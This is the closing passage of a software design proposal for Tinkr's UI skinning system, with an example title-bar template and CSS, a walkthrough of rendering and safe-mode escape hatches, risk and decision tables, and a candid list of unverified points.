Note that the folder's **path** is in the bundle's `title` attribute, not a VM string. The template can show the name but has no path to print, and has no way to read attributes. That is the F4 lesson applied to VMs: put only what the skin needs to *display* into fields.

`orrery/horizon.html`:

```html
<header class="orr-horizon" tk-bind="root" tk-attr:data-platform="platform">
  <div class="orr-sky" tk-bind="drag"></div>
  <div class="orr-west">
    <button class="orr-plain" tk-bind="railToggle.button"><tk-icon tk-bind="railToggle.icon"></tk-icon></button>
    <tk-port name="collapsedRail"></tk-port>
    <button class="orr-plain orr-folder" tk-bind="folder.button">{{ folder.name }}<tk-icon tk-bind="folder.chevron"></tk-icon></button>
    <button tk-if="branch" class="orr-plain orr-branch" tk-bind="branch.button">
      <tk-icon tk-bind="branch.icon"></tk-icon>{{ branch.name }}
      <span tk-if="branch.changed > 0" class="orr-dot" aria-hidden="true"></span>
    </button>
  </div>
  <div class="orr-zenith">
    <button class="orr-sun" tk-bind="logo.button">
      <tk-port name="logoMark"></tk-port>
      <span tk-if="logo.updateAvailable" class="orr-flare" aria-hidden="true"></span>
    </button>
    <button class="orr-search" tk-bind="search.button">{{ search.placeholder }}<kbd tk-if="search.shortcut">{{ search.shortcut }}</kbd></button>
  </div>
  <div class="orr-east">
    <tk-port name="run"></tk-port><tk-port name="actions"></tk-port><tk-port name="layout"></tk-port><tk-port name="end"></tk-port>
    <div tk-if="window" class="orr-planets">
      <button class="orr-planet orr-min" tk-bind="window.minimize"></button>
      <button class="orr-planet orr-max" tk-bind="window.maximize"></button>
      <button class="orr-planet orr-close" tk-bind="window.close"></button>
    </div>
  </div>
</header>
```

`orrery/horizon.css` (main points):

```css
/* A band 52px tall whose lower edge is an arc: the corners lift to 36px, the middle hangs to 52px. */
.orr-horizon { position: relative; display: grid; grid-template-columns: 1fr auto 1fr; align-items: start; block-size: 52px;
  background: radial-gradient(ellipse 55% 160% at 50% -60%, color-mix(in srgb, var(--tk-accent) 22%, transparent), transparent 70%), var(--tk-window);
  clip-path: ellipse(75% 100% at 50% 0); }
/* The drag region fills the band behind everything; containers let the pointer through to it, buttons don't. */
.orr-sky { position: absolute; inset: 0; }
.orr-west, .orr-zenith, .orr-east { position: relative; display: flex; align-items: center; gap: 4px; block-size: 36px; pointer-events: none; }
.orr-west > *, .orr-zenith > *, .orr-east > * { pointer-events: auto; }
.orr-zenith { flex-direction: column; block-size: 52px; justify-content: flex-end; }
.orr-sun { inline-size: 30px; block-size: 30px; border-radius: 50%; box-shadow: 0 0 18px color-mix(in srgb, var(--tk-accent) 45%, transparent); }
.orr-search { block-size: 20px; padding: 0 12px; border: 1px solid var(--tk-border); border-radius: 999px; font-size: calc(11px * var(--tk-text-scale)); }
/* A 24px hit box around a 12px planet: the visible body is ::before. */
.orr-planet { position: relative; inline-size: 24px; block-size: 24px; padding: 0; border: 0; background: none; }
.orr-planet::before { content: ''; position: absolute; inset: 6px; border-radius: 50%; background: var(--tk-text-muted); }
.orr-close:hover::before { background: var(--tk-danger); }
.orr-planet:focus-visible { outline: 2px solid var(--tk-focus, var(--tk-accent)); border-radius: 50%; }
```

How it goes end to end:
- **Compile.** Paths are checked against `TitleBarVM@0`. The required bundles (`root`, `drag`, the logo/railToggle/folder/search buttons, all three `window.*` when present) and the required ports (`logoMark`, `run`, `actions`, `layout`, `end`, `collapsedRail`) are all placed. It passes.
- **Render.** The ports are moved into place once. `RunMenu`, `LayoutMenu`, plugins' title-bar actions and `PluginSlot titlebar.end` live there unchanged, teleported by `TitleBar.vue`. Menus still open from the layer (anchored to the bundle element they got in `on.click(e, el)`).
- **Dragging.** On Linux and macOS, `data-tauri-drag-region="deep"` sits on `.orr-sky`, and the containers pass the pointer through, so empty sky drags and buttons don't. On Windows, the delegated `mousedown` on the drag bundle calls the same `titleBarDrag` handler as today (`TitleBar.vue:44-47`). The `region` check confirms `.orr-sky` has a non-zero box. **Not verified:** the Electron shell's drag mechanism (`electron/src/window.cjs`). The bundle hides the difference, but the prototype must check it.
- **The first draft fails, as intended.** In the first version the planets were 12px buttons. The geometric check doesn't apply because the title bar isn't protected, but the **target-size warning** in the preview flags `window.close: 12×12 px, under 24×24`, and the author fixes it with the `::before` pattern above. *Proposal inside the proposal:* make `window.close` a **required 24×24** bundle (a failure, not a warning), because a close button you can't hit makes Tinkr hard to quit. It's a small rule with no downside.
- **Preview.** In Appearance, the Orrery card's ··· menu has **Preview skins**. That opens a gallery like the Components panel's (§8.2), rendering both skins on the fixture VMs (macOS with no window buttons, a long folder name, a branch with changes, an update available, every "Controls show" value, text scale 1 and 1.5, light and dark). Each preview shows its conformance results and timings, and the window does not change. Handlers in previews are inert.
- **Applying.** Picking the card applies the tokens, icons and both skins. If the theme is a folder's scoped theme, the title bar re-skins when a chat in that folder comes on screen. That is one ~2 ms mount, the same moment the tokens repaint.
- **Getting out.** Appearance is an escape hatch, so its cards are drawn by Tinkr. The command palette (`Ctrl+Shift+P`, also an escape hatch) has "Appearance: use Tinkr's look", which sets `appearance.skins` to all `default` and keeps the tokens. The fixed `Ctrl+Alt+Shift+S` turns on safe mode, which shows the System theme and drops all skins.
- **Protected UI under Orrery.** Orrery doesn't skin the permission card or Stop, so they get Orrery's tokens and default skins. If Orrery's *CSS* made the pending card's text unreadable (for example, a `chat` background image at full opacity behind brass-on-gold text), the readability check fails, the plain look is applied while the card is pending, and the Console names `theme user.orrery`.

---

## 10. Risks, rejected alternatives and decisions

### 10.1 Risks (honest about cost)

| Risk | Likelihood / impact | Mitigation |
|---|---|---|
| **Scope.** All of it is now one release (D3). The chat steps are as large as the rest combined, and the icon work already built waits for the whole release. | High / High | Steps that each merge with the app working (§7.1); the prototype gate before anything public; the cut line after step 4 if step 5 runs long. The dock and panels stay out. |
| **Contract churn after going public**, made likelier by shipping views in the same release as the prototype | Medium / High | The maintainer reviews VM shapes at the step 2 gate; the title bar, rail, composer and chat log are `@0` (experimental) in 3.1.0; per-target majors with one-release adapters after that. |
| **Two renderers creep back** (Vue-native defaults for speed) | Medium / Medium | One renderer by default; the golden-markup test if the §6.2 gate fails. |
| **Scoped-CSS breakage when moving call sites to `Tk` and `IconButton`** (F8) | High / Low | `class`, `style` and `data-v-*` forwarding; a CSS pass in each migrating pull request; screenshot comparison in the second copy. |
| **Engine gaps** (`@scope`, top-layer `!important`, `clip-path` performance in WebKitGTK) | Medium / Medium | Questions on the step 2 exit list, with fallbacks named (compile-time prefixing, random attribute names, the `--tk-motion` and "Reduce effects" path). |
| **A buggy code skin on a permission card** (now allowed, D1) | Medium / Medium | Action words written by `ctx.bind`, the pending watch, disarming, fallback to the default skin, then the plain look (§3.2). The `skins:prompts` permission makes it visible which plugins do this. |
| **Visual covering with `pointer-events: none`** (§3.2) | Low / Medium | Overlay-box intersection for `api.ui`; the plain look; documented residual risk. Under the trust model this is an accident case only. |
| **The template language grows into a programming language** | Medium / Medium | Fixed grammar (§2.1); new needs go into VMs as computed fields, not into expressions. |
| **Chat log performance while streaming** | Medium / High | Runtime-owned keyed rows, per-message revisions, budgets with automatic fallback, measured at the step 2 gate before step 5 starts. |
| **Card skins removed** (D6) | Low / Low | None of the user's plugins use `registerSkin`; the alias keeps it working for 3.1.0; `test/cardSkins.test.ts` checks the `skin:` line gives the same result. |
| **Agents (Claude) writing themes** that fail conformance repeatedly | Medium / Low | `api.skins.check` and `reload_plugin` report problems with positions; the guide shows the template first; Claude's `inspect_ui` reports fallbacks. |

### 10.2 Rejected alternatives

| Alternative | Why not |
|---|---|
| **Re-register a component id to replace it** (newest wins, like icons) | The registry deliberately refuses (F1). Replacing the logic would also drop the ARIA and keyboard guarantees, and load order would pick the winner. A skin replaces only DOM. |
| **Vue SFCs or render functions as the public skin format** | It makes Vue's major version a public contract, JSON themes can't use it, plugins aren't Vue, and it ships two renderers. |
| **Vue reactivity (proxies) as the VM** | Not serializable (previews, fixtures, CDP), invisible to templates, and ties plugins to Vue's semantics. Stores still use it *inside* the model; the skin sees snapshots. |
| **General HTML plus a sanitizer (DOMPurify-style)** | A larger allowlist that is harder to reason about, and bindings are still needed. A parser and rebuild of our own copies the svg card's reviewed approach. |
| **Expressions in templates** (JS-like) | Needs an evaluator, which is both attack surface and a performance risk, and VMs can compute what's needed. The comparator grammar covers the layout cases found (Orrery's `count > 8`, `selectedIndex >= 0`). |
| **Worker or iframe sandbox for render functions** | The plugin is already unsandboxed in the window (F3), so this protects against nothing it couldn't do directly. It costs an async hop and a serialized VM for each render. Revisit if plugins are ever sandboxed. |
| **Shadow DOM per skin** | Breaks the parts contract (`[data-tk-part~=…]` from document CSS), `inspect_ui`, and theme CSS reaching inside. `::part()` is a different selector model. |
| **Protected UI for templates only** (the first draft of D1) | Safe against hostile code, but that isn't the threat under the trust model, and it would rule out code-drawn prompts entirely. Replaced by `skins:prompts` plus the protections against accidents. |
| **Skins stacking freely, several plugins per target** | Untestable combinations. Stacking is one explicit level (`base`), plus one hand-off with `ctx.skin`; layer-1 CSS still stacks. |
| **Keeping card skins beside the new skins** | Two features with the same name doing overlapping things. Colour-only skins do everything card skins did (D6). |
| **Big-bang rewrite into a new view layer** | Rejected by the maintainer's direction, and by the inventory: XL views (ChatView, DockLayout, ChatList) need their own designs. |

### 10.3 Decisions (taken by the maintainer, 2026-12-13)

| # | Question | Decided | What it means in this design |
|---|---|---|---|
| **D1** | Can code skins redraw protected UI (permission, plan, question and start-chat cards, the Stop button)? | **Yes**, as a middle ground: allowed with a separate `skins:prompts` permission. | Tinkr writes each action's word onto its button; actions stay disarmed until the visibility check passes; a watch re-checks while the card is pending; failures fall back (§2.2, §3.2). The aim is catching mistakes, not hostile code. |
| **D2** | Close the existing leak through theme CSS (F4)? | **Yes.** Theme CSS loads only its own files and the hosts it lists in `"remote"`, which the user sees when first picking the theme. Plus a plain warning that plugins are code and should come only from people you trust. | `theme/cssUrls.ts` refuses other hosts (step 1); `ThemeDefinition.remote`; approval dialog and docs carry the warning (§2.3). |
| **D3** | What goes into 3.1.0? | **All of it:** the public API, control skins, title bar and rail, composer, chat log and protected cards. | §7.1 steps 1–6, with the prototype gate inside the cycle. Panels and the dock come later. |
| **D4** | Who turns a skin on? | **Not registration.** Theme or user, **with overrides where possible.** | The user's choice per target beats the theme; `api.skins.use` lets a plugin switch; a theme plugin can change its own skins live; an instance can ask for a named skin (§1.7). |
| **D5** | What is never skinned? | **The command palette, Appearance and Tinkr's confirm dialogs.** The safe-mode bar needs no rule (it only shows while themes are off). A task's Stop in Tasks is an ordinary button. | `data-tk-skins="off"` on the three escape hatches (§3.2, §6.5). |
| **D6** | What happens to card colour skins? | **Replaced** by the new skins. | Colour-only skins for `card:*` targets; the `skin:` line keeps working; `registerSkin` is an alias for 3.1.0 and removed in 3.2.0 (§1.7, §8.1). |
| **D7** | May Claude change skins without asking? | **Yes, by the permission mode:** asked in default mode, not under "Always allow" or auto, including skins for permission prompts. | `appearance.skins` is an ordinary setting, not in `GUARDED_SETTINGS` (§2.3, §8.1). A "random skins" theme is possible with `ctx.skin` (§1.4), picking when a control first appears rather than on every update. |

---

## Appendix: what I did not verify

- How the Electron shell implements title-bar dragging (`electron/src/window.cjs`). Only the Tauri path in `TitleBar.vue` was read.
- `@scope` support and top-layer `!important` precedence in WebKitGTK, WebView2 and WKWebView.
- Real timings. Every number in §5 is a proposal until the prototype measures it.
- `perf/` and `docs/perf-ui-lag.md` in depth, and whether `ChatView` virtualizes rows today. §5 assumes not and owns that in the runtime.
- Whether a CSP would break the Browser panel, map tiles (`electron/src/mapTiles.cjs`) or card templates' sandboxed frames (which D2's narrower fix avoids).
- Line counts in §6.5 are from simple `awk` ranges over `<script>` and `<template>` and include comments. They are good for ranking, not for estimates.
